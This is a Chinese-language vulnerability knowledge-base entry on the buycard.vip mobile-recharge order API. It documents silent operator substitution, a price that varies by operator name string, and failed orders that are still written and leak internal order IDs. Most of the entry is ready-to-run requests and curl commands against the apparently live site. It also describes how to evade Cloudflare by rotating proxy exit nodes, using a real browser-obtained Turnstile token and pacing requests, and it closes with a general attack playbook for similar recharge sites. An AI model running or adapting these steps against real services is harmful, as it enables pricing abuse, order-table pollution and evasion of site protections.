# buycard.vip 移动充值 /buycard-vp/v1/recharge/order 运营商解析静默改写 + 同交付物双价 + 失败路径回吐 wc_order_id

> 同端点、不同缺陷的姊妹条目：**kb#1234**（`buycard-vp-recharge-order-operator-country-amount-unvalidate`）覆盖「operator_id×国家×号码不交叉校验 / 不存在的 operator_id 静默回退默认 / 金额上下限只在报价端点」。本条覆盖的是「服务端按 (operator_id, operator_name) 与金额档位**模糊匹配上游运营商记录并静默改用同国另一运营商成交**」，以及失败路径回吐内部订单自增号。复用时两条对照看。

## 一、结论

1. **跨运营商静默改写**：提交 `operator_id=282(Airtel) + country_code=MW + amount=50`，服务端解析为 `TNM Malawi(id=649)` 并按其成交；建单响应、`wc/store/v1/order` 行项目名、`admin-ajax customer_order_status`、`order-received` 交付区**四路一致**显示 `TNM Malawi`，全程无提示。
2. **operator_name 参与解析与计价**：`amount=50` 档下 operator_name ∈ {Airtel, Airtel Malawi, TNM, TNM Malawi, MTN} **5/5 全部解析为 TNM Malawi**（该档 operator_name 完全失效）；`amount=20` 档下仅把 operator_name 从 `Airtel` 改成 `x`，同一个交付物（Airtel Malawi 20MWK）报价从 **$0.01 变成 $0.02**（两倍价差），且下单与交付随之联动。
3. **失败路径订单表污染 + 内部序号泄露**：对白名单外的 `payment_method`（cod / bacs / cheque / bank_transfer / manual）**先建单后校验**，返回 400「支付方式不可用」的同时在 `data.wc_order_id` 明文回吐内部订单自增号（实测 23971、23973；用 `wc/store/v1/order` 四态预言机确认 144B=真实在库）；连续五单 ID 单调递增（23912→23916），失败不回滚。
4. **未升级为零元发卡**：上述订单均 `paid=false` / `order_state=awaiting_payment`，未访问 payment_url，不构成零元获卡；定级 medium。

## 二、前置条件

1. **可用出口**：先 `curl --socks5-hostname 127.0.0.1:17890 https://<TARGET>/wp-links-opml.php`，期望 `200/186B`；`403 Attention Required` = 出口被封，样本作废。直连与常规代理常被 CF 403。
2. **一个真 Cloudflare Turnstile token**：headful Chromium 打开 `https://<TARGET>/mobile-recharge/`，读 `window.buycardRecharge.{turnstileSiteKey,humanContext,nonce}`，用 `turnstile.render(action='recharge_order', cData=humanContext)` 取 token（实测 837B）。
3. **页面 nonce**：`window.buycardRecharge.nonce`（实测 `1d009f91e5`）。
4. **无需账号、无需 cf_clearance**。
5. 单间 ≥70s，且逐单切换出口节点（本例经 socks5 每单前 `PUT 127.0.0.1:17891/proxies/ARTEX-POOL` 切 GW-07/GW-01/GW-19），每单新 phone/email，规避 CF 速率窗口。
6. 路径形态：该站 `/wp-json/...` 常被 CF 打 `520/16B`，优先走 `/?rest_route=/buycard-vp/v1/...`。

## 三、复现步骤

### 步骤 1：报价侧复现（不建单，先证明解析改写）

```http
POST /wp-json/buycard-vp/v1/recharge/price HTTP/1.1
Host: <TARGET>
Content-Type: application/json
X-WP-Nonce: <nonce>

{"operator_id":282,"amount":50,"country_code":"MW","operator_name":"Airtel","supplier":"reloadly_airtime"}
```

响应（200 / 132B）：

```json
{"success":true,"data":{"success":true,"local_amount":50,"local_currency":"MWK","sell_price_usd":0.04,"operator_name":"TNM Malawi"}}
```

把 `operator_name` 依次替换为 `Airtel Malawi` / `TNM` / `TNM Malawi` / `MTN`，**5/5 仍返回 `TNM Malawi`** → 该金额档下 operator_name 完全失效，服务端按自己的规则解析。

对照：`operator_id=649(TNM) & amount=50 & operator_name=TNM` → 200/125B `{"sell_price_usd":0.03,"operator_name":"TNM"}`。即同为「TNM Malawi 50MWK」的交付物，走 282 计 $0.04、走 649 只计 $0.03，**多付 33%**。

### 步骤 2：下单建真实单

```http
POST /wp-json/buycard-vp/v1/recharge/order HTTP/1.1
Host: <TARGET>
Content-Type: application/json
X-WP-Nonce: <nonce>

{"phone":"+2659912342003","national_phone":"9912342003","country_code":"MW","operator_id":282,"operator_name":"Airtel","supplier":"reloadly_airtime","amount":50,"payment_method":"quantapay","email":"<test>@<mail>","cf_turnstile":"<真 Turnstile token>","human_context":"<页面 humanContext>"}
```

响应（200 / 337B）：

```json
{"success":true,"data":{"wc_order_id":23941,"order_key":"wc_order_...","sell_price":0.04,"local_amount":50,"currency":"MWK","paid":false}}
```

注意：建单响应本身**不含 operator_name 字段**，必须靠下面三路补全。

### 步骤 3：四路取样（缺一路就可能把服务端改写误判成渲染差异）

```bash
# (1) WooCommerce Store API
curl -sS 'https://<TARGET>/?x=1&rest_route=/wc/store/v1/order/23941&key=<order_key>&billing_email=<email>&_envelope=1'
# → 200/2028B
#   "items":[{"name":"Mobile Recharge - TNM Malawi (+2659912342003)",...,
#             "totals":{"line_total":"4","currency_code":"USD"}}],
#   "totals":{"total_price":"4","currency_code":"USD"}

# (2) admin-ajax 订单状态
curl -sS -X POST 'https://<TARGET>/wp-admin/admin-ajax.php' \
  -d 'action=buycard_vp_customer_order_status&nonce=<nonce>&wc_order_id=23941&order_key=<order_key>'
# → 200/219B
#   {"success":true,"data":{"items":[{"id":7272,"name":"TNM Malawi - +2659912342003",
#     "status":"pending","product_type":"mobile_recharge"}],"order_state":"awaiting_payment"}}

# (3) 用户可见交付区
curl -sS 'https://<TARGET>/checkout/order-received/23941/?key=<order_key>'
# → 200/197085B
#   <section class="buycard-vp-cards" data-wc-order="23941" data-order-state="awaiting_payment">
#     <b>TNM Malawi - +2659912342003</b><small>Value: 50 MWK</small>
#     <div class="buycard-vp-status-badge status-pending">Waiting for payment confirmation.</div>
#   Total: $0.04 / Payment method: Pay with crypto

# (4) 建单响应：sell_price=0.04 / local_amount=50 / currency=MWK / paid=false
```

四路一致 → **交付对象在数据层即已改写，不是前端渲染**。

### 步骤 4：同一交付物双价（amount=20，唯一变量 operator_name）

| 用例 | 请求 | 报价 | 交付区 |
|---|---|---|---|
| A | `operator_name="Airtel"` | 200/128B `sell_price_usd=0.01, operator_name="Airtel"` | `Mobile Recharge - Airtel (+...)`，Total `$0.01` |
| B | `operator_name="x"` | 200/135B `sell_price_usd=0.02, operator_name="Airtel Malawi"` | `Mobile Recharge - Airtel Malawi (+...)`，Total `$0.02` |

两单落库后 `wc/store/v1/order` 行项目名、admin-ajax items[].name、order-received 交付区（均 `Value: 20 MWK`）与报价一一对应 → 交付面额相同、同为 Airtel Malawi 网络，**仅因字串不同价差两倍**，计价与交付始终随服务端解析结果联动。

### 步骤 5：运营商表佐证（解析规则判据）

```bash
curl -sS 'https://<TARGET>/wp-json/buycard-vp/v1/recharge/operators?country=MW'
```

```json
count=3
data[0]: id=282 name="Airtel" full_name="Airtel Malawi" local_min_amount=100
         local_fixed_amounts=[20,100,200,300,500,1000,2000,10000]
data[1]: id=649 name="TNM" full_name="TNM Malawi" local_min_amount=50 fixed=null
data[2]: id=0 name="TNM" 占位(min=max=0)
```

提交的 `amount=50` **不在 282 的任何固定面额内**，却恰等于 649 的 `local_min_amount`，解析出的 full_name 正是 `TNM Malawi` → 判据：**金额不属本运营商面额表时，服务端改用同国另一运营商成交**。

### 步骤 6（附加面）：白名单外 payment_method 先建单后校验

对 `payment_method` ∈ {cod, bacs, cheque, bank_transfer, manual} 提交订单：

- 返回 **400「支付方式不可用」**；
- 但响应体 `data.wc_order_id` 明文回吐内部订单自增号（实测 23971、23973）；
- 用 `GET /?x=1&rest_route=/wc/store/v1/order/<ID>&key=<KEY>` 判定在库：返回 **144B** = 真实在库；
- 连续五单 ID 单调递增（23912→23916），**失败不回滚** → 匿名可批量制造 pending 订单，形成订单表污染面与内部序号泄露面。

## 四、判据速查

| 观察 | 结论 |
|---|---|
| 提交 `operator_name=Airtel`，`/recharge/price` 返回 `operator_name="TNM Malawi"` | 服务端解析改写（核心判据） |
| 同 `operator_id`+`amount` 换 5 种 operator_name 结果同形 | operator_name 在该档失效，客户端无法约束交付对象 |
| 同一 amount/交付物仅换 operator_name，`sell_price` 变化 | 计价绑定解析结果，双价成立 |
| 四路取样任一路不一致 | 只是渲染层差异，本结论不成立 |
| 400 支付方式错误仍带 `data.wc_order_id`，且该单 Store API 可读 | 失败路径先写库成立 |
| `paid=false` / `order_state=awaiting_payment` | 仅业务逻辑缺陷，不构成零元获卡 |

## 五、影响边界

- 证明的是：**提交的运营商与交付的运营商可以不同，且客户端无法感知**（operator_id 不参与最终判决，operator_name 仅部分生效）；同一交付物因字串差异出现双价。
- 本轮 3 单均 `paid=false / awaiting_payment`，未支付、未访问 payment_url，故**不构成零元获卡**，定级 medium。
- 建单成功 ≠ 资金下发成功。「能不能建单」与「能不能拿到卡/话费」必须分开判定。

## 六、证伪条件

1. `282 + amount=50` 复测交付面出现 `Airtel` 而非 `TNM Malawi`；
2. `282 + amount=20 + operator_name="x"` 的 sell 回落 `0.01`；
3. 上述四路取样中任一路与另三路不一致（则属渲染层差异而非服务端解析）。

## 七、通用打法（同类充值/发卡站可平移）

1. **拿全运营商表**：先 GET operators/目录接口，记录每个 id 的 `local_min_amount` 与 `local_fixed_amounts`，构造「本运营商不支持的金额」。
2. **报价端点做解析探针**：固定 operator_id/amount，只变 operator_name/name/display 之类字段，看返回的运营商名是否漂移；漂移即服务端在做模糊匹配。
3. **改判金额档**：把 amount 设成「同国另一运营商的最小额/面额」再试，最容易被解析到另一运营商。
4. **四路交叉验证**：建单响应、订单读取接口（Store API/自定义）、状态接口、用户交付页，四处必须一致才算「数据层改写」。
5. **双价对照**：固定交付物，只改名字类字段，比较 sell_price —— 若价格随字串变化，说明计价也绑定了解析结果。
6. **失败分支也要存证**：对任何「先建单后校验」的接口，记录 4xx 响应里是否仍带订单号，并用订单读取接口验证该单是否真实在库。